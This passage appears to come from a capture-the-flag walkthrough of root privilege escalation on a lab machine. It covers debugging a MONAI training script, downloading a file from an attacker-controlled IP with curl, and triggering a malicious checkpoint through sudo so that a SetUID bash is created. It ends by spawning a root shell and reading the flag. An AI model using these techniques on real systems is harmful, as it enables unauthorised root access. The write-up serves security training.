    return self._transform(index)
           ~~~~~~~~~~~~~~~^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/monai/data/dataset.py", line 94, in _transform
    return self.transform(data_i)
           ~~~~~~~~~~~~~~^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/monai/transforms/compose.py", line 346, in __call__
    result = execute_compose(
        input_,
    ...<8 lines>...
        log_stats=self.log_stats,
    )
  File "/usr/local/lib/python3.13/dist-packages/monai/transforms/compose.py", line 116, in execute_compose
    data = apply_transform(
        _transform, data, map_items, unpack_items, lazy=lazy, overrides=overrides, log_stats=log_stats
    )
  File "/usr/local/lib/python3.13/dist-packages/monai/transforms/transform.py", line 180, in apply_transform
    raise RuntimeError(f"applying transform {transform}") from e
RuntimeError: applying transform <monai.transforms.io.dictionary.LoadImaged object at 0x7ff3ddf2d940>
```

![expand](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/09/d003c6ff7b8f3bed.png)

It crashed in `build_model`:

```python
def build_model(dataloader=None, hidden_dim=128):
    if dataloader is None:
        raise ValueError("Dataloader must be provided to infer input size.")
    sample_batch = next(iter(dataloader))["image"].to(torch.device("cpu"))
    n_features = sample_batch.numel() // sample_batch.shape[0]
    logger.info(f"Auto-detected input features: {n_features}")
    model = nn.Sequential(
        nn.Flatten(),
        nn.Linear(n_features, hidden_dim),
        nn.ReLU(),
        nn.Linear(hidden_dim, 1)
    )
    return model
```

At the line that sets `sample_batch`, it’s trying to load an image, but the `processed` directory has `.txt` files that came from `pdf_watcher.py` processing uploaded PDFs. `txt` is in the script’s `ALLOWED_EXTS`, so it picks them up as training data, and they lead to a crash. I need to get a valid image in that directory. I’ll upload one:

```ruby
datawrangler@data-wrangler:/datastore$ curl 10.10.15.169/0xdf.png -o processed/scan.png
  % Total    % Received % Xferd  Average Speed   Time    Time     Time  Current
                                 Dload  Upload   Total   Spent    Left  Speed
100 49946  100 49946    0     0   578k      0 --:--:-- --:--:-- --:--:--  580k
datawrangler@data-wrangler:/datastore$ rm processed/*.txt
```

Now I’ll run again:

```python
developer@bedside:~$ sudo python3 /opt/trainer/bedside_trainer.py
2026-12-01 02:38:33,588 | INFO | Device: cpu
2026-12-01 02:38:33,590 | INFO | Using 1 samples for training.
2026-12-01 02:38:33,644 | INFO | Auto-detected input features: 16384
2026-12-01 02:38:33,658 | INFO | Found checkpoint /datastore/checkpoints/checkpoint.pt, loading with CheckpointLoader (callable mode)...
Traceback (most recent call last):
  File "/opt/trainer/bedside_trainer.py", line 276, in <module>
    main()
    ~~~~^^
  File "/opt/trainer/bedside_trainer.py", line 227, in main
    loader(engine)  # invoke the handler directly
    ~~~~~~^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/monai/handlers/checkpoint_loader.py", line 146, in __call__
    Checkpoint.load_objects(to_load=self.load_dict, checkpoint=checkpoint, strict=self.strict)
    ~~~~~~~~~~~~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/ignite/handlers/checkpoint.py", line 624, in load_objects
    _tree_apply2(_load_object, to_load, checkpoint_obj)
    ~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/ignite/utils.py", line 209, in _tree_apply2
    _tree_apply2(func, _CollectionItem.wrap(x, k, v), y[k])
    ~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/ignite/utils.py", line 216, in _tree_apply2
    return func(x, y)
  File "/usr/local/lib/python3.13/dist-packages/ignite/handlers/checkpoint.py", line 613, in _load_object
    obj.load_state_dict(chkpt_obj, **kwargs)
    ~~~~~~~~~~~~~~~~~~~^^^^^^^^^^^^^^^^^^^^^
  File "/usr/local/lib/python3.13/dist-packages/torch/nn/modules/module.py", line 2516, in load_state_dict
    raise TypeError(
        f"Expected state_dict to be dict-like, got {type(state_dict)}."
    )
TypeError: Expected state_dict to be dict-like, got <class 'int'>.
```

It crashes again, but this time in `Checkpoint.load_objects`, after the checkpoint has been loaded. My payload has already run, and the crash is because `os.system` returned 0, which isn’t a valid state dict. My SetUID `bash` is there:

```
developer@bedside:~$ ls -l /var/tmp/0xdf 
-rwsrwsrwx 1 root root 1298416 Dec  1 02:38 /var/tmp/0xdf
```

I’ll run it to get a shell (using `-p` to not drop privs):

```
developer@bedside:~$ /var/tmp/0xdf -p
0xdf-5.2#
```

And grab the flag:

```
0xdf-5.2# cat /root/root.txt
0b275428************************
```
